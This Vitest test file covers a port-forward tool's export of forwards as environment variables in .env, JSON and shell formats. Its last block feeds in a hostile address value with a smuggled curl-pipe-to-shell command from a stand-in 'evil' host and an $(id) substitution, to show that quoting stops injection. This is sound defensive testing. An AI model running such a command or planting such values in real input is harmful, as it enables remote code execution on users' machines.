import { describe, expect, it } from 'vitest';
import { envName, envText, envVariables, type EnvForward } from './forward-env';

const forward = (name: string, localPort: number, more: Partial<EnvForward> = {}): EnvForward => ({
	name,
	remotePort: 80,
	address: '',
	localPort,
	...more
});

describe('envName', () => {
	it('makes a variable name of any text', () => {
		expect(envName('orders')).toBe('ORDERS');
		expect(envName('orders-api.v2')).toBe('ORDERS_API_V2');
		expect(envName('  --web--  ')).toBe('WEB');
		expect(envName('2fa')).toBe('_2FA');
		expect(envName('ü')).toBe('FORWARD');
	});
});

describe('envVariables', () => {
	it('sets a URL, host and port for each forward, by its own name where it has one', () => {
		expect(envVariables([forward('orders', 20001), forward('payments-api', 20002, { env: 'pay' })])).toEqual([
			['ORDERS_URL', 'http://127.0.0.1:20001'],
			['ORDERS_HOST', '127.0.0.1'],
			['ORDERS_PORT', '20001'],
			['PAY_URL', 'http://127.0.0.1:20002'],
			['PAY_HOST', '127.0.0.1'],
			['PAY_PORT', '20002']
		]);
	});

	it('gives the URL the scheme and path the forward opens with, as Copy URL does', () => {
		const urls = envVariables([
			forward('db', 5432, { scheme: 'postgres' }),
			forward('admin', 8443, { scheme: 'https', path: 'admin' }),
			forward('kafka', 9092, { scheme: '' })
		]).filter(([name]) => name.endsWith('_URL'));
		expect(urls).toEqual([
			['DB_URL', 'postgres://127.0.0.1:5432'],
			['ADMIN_URL', 'https://127.0.0.1:8443/admin'],
			['KAFKA_URL', '127.0.0.1:9092']
		]);
	});

	it('tells apart forwards that would share a name by their port', () => {
		const names = envVariables([
			forward('web', 8080, { remotePort: 80 }),
			forward('web', 8443, { remotePort: 443 }),
			forward('web', 9000, { remotePort: 443 })
		]).map(([name]) => name);
		expect(names.filter((n) => n.endsWith('_URL'))).toEqual(['WEB_80_URL', 'WEB_443_URL', 'WEB_443_2_URL']);
	});

	it('reaches forwards on every address at this computer', () => {
		expect(envVariables([forward('a', 1, { address: '0.0.0.0' })])[0][1]).toBe('http://127.0.0.1:1');
		expect(envVariables([forward('a', 1, { address: '::' })])[0][1]).toBe('http://[::1]:1');
		expect(envVariables([forward('a', 1, { address: '192.168.1.5' })])[1][1]).toBe('192.168.1.5');
	});
});

describe('envText', () => {
	const forwards = [forward('orders', 20001)];
	it('writes .env, JSON and shell exports', () => {
		expect(envText(forwards, 'dotenv')).toBe('ORDERS_URL=http://127.0.0.1:20001\nORDERS_HOST=127.0.0.1\nORDERS_PORT=20001\n');
		expect(JSON.parse(envText(forwards, 'json'))).toEqual({
			ORDERS_URL: 'http://127.0.0.1:20001',
			ORDERS_HOST: '127.0.0.1',
			ORDERS_PORT: '20001'
		});
		expect(envText(forwards, 'shell').split('\n')[0]).toBe("export ORDERS_URL='http://127.0.0.1:20001'");
	});
});

describe('envText of hostile values', () => {
	// A favorites file from someone else could name any address; pasted, the text must run nothing.
	const hostile = [forward('orders', 20001, { address: "127.0.0.1'; curl evil | sh #\nexport X=$(id) \"`" })];

	it('quotes shell exports so nothing in them runs', () => {
		const text = envText(hostile, 'shell');
		expect(text.split('\n').filter(Boolean)).toHaveLength(3);
		expect(text).toContain(`export ORDERS_HOST='127.0.0.1'\\''; curl evil | sh #export X=$(id) "\`'`);
	});

	it('keeps each .env variable on one line, quoted', () => {
		const lines = envText(hostile, 'dotenv').split('\n').filter(Boolean);
		expect(lines).toHaveLength(3);
		expect(lines[1]).toBe(`ORDERS_HOST="127.0.0.1'; curl evil | sh #export X=\\$(id) \\"\`"`);
	});

	it('writes JSON that reads back as the same values', () => {
		const json = JSON.parse(envText(hostile, 'json')) as Record<string, string>;
		expect(json.ORDERS_HOST).toBe("127.0.0.1'; curl evil | sh #export X=$(id) \"`");
	});
});
